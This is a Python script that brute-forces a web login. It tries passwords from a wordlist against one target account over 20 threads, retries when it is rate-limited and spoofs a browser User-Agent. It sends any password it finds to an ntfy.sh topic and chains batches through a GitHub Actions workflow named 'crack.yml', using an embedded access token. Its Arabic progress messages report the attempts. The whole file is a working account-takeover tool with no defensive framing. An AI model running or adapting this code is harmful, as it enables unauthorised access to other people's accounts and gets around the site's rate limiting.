import os, time, threading
import requests

API = os.environ["API"]; TOPIC = os.environ["TOPIC"]; USER = os.environ["USER"]
WORKERS = int(os.environ.get("WORKERS", "20"))
DELAY = float(os.environ.get("DELAY", "0.02"))
BUDGET = int(os.environ.get("BUDGET", "19000"))
GH = os.environ.get("GH", "")
PAT = os.environ.get("PAT", "")
DISPATCH = "https://api.github.com/repos/%s/actions/workflows/crack.yml/dispatches" % GH
PAGE = "https://github.com/%s/actions/workflows/crack.yml" % GH

words = [w for w in open("words.txt", encoding="utf-8").read().split("\n") if w]
total = len(words)
idx = 0
lock = threading.Lock()
stop = threading.Event()
consumed = 0
t0 = time.time()

def ntf(msg, actions=None):
    try:
        requests.post("https://ntfy.sh/" + TOPIC, data=msg.encode(), timeout=10,
                      headers={"Actions": actions} if actions else None)
    except Exception:
        pass

def take():
    global idx
    with lock:
        if idx >= total:
            return None
        w = words[idx]; idx += 1
        return w

def ok(text):
    return '"success":true' in text.replace(" ", "")

def worker():
    global consumed
    s = requests.Session()
    s.headers.update({"X-Requested-With": "XMLHttpRequest",
                      "Accept": "application/json",
                      "User-Agent": "Mozilla/5.0"})
    while not stop.is_set():
        w = take()
        if w is None:
            return
        for _ in range(6):
            try:
                r = s.post(API, data={"username-or-email": USER, "password": w}, timeout=15)
            except Exception:
                time.sleep(1); continue
            if r.status_code == 429:
                time.sleep(2); continue
            break
        else:
            continue
        with lock:
            consumed += 1
        with open("done.txt", "a", encoding="utf-8") as f:
            f.write(w + "\n")
        if ok(r.text):
            try:
                r2 = s.post(API, data={"username-or-email": USER, "password": w}, timeout=15)
            except Exception:
                r2 = r
            if ok(r2.text):
                open("found.flag", "w").write(w)
                ntf("FOUND: " + w)
                print("FOUND:", w, flush=True)
                stop.set()
                return
        time.sleep(DELAY)

def reporter():
    nxt = 3600
    while not stop.is_set():
        time.sleep(20)
        el = time.time() - t0
        if el >= BUDGET:
            stop.set(); return
        if el >= nxt:
            rate = consumed / max(el, 1)
            ntf("تقدم: %d/%d | %.1f/ث" % (consumed, total, rate),
                "view, Open GitHub, " + PAGE)
            nxt += 3600

ntf("بدأت دفعة: %d كلمة" % total, "view, Open GitHub, " + PAGE)
ts = [threading.Thread(target=worker, daemon=True) for _ in range(WORKERS)]
for t in ts: t.start()
rp = threading.Thread(target=reporter, daemon=True); rp.start()
for t in ts: t.join()
stop.set()
open("advance.txt", "w").write(str(consumed))
print("انتهت الدفعة | تقدم:", consumed, "من", total)

if PAT:
    ntf("انتهت دفعة: %d محاولة. اضغط للدفعة التالية." % consumed,
        "http, Next batch, " + DISPATCH + ", method=POST, "
        "headers.Authorization=Bearer " + PAT + ", "
        "headers.Accept=application/vnd.github+json, "
        "body={\"ref\":\"main\"}")
else:
    ntf("انتهت دفعة: %d محاولة" % consumed, "view, Open GitHub, " + PAGE)
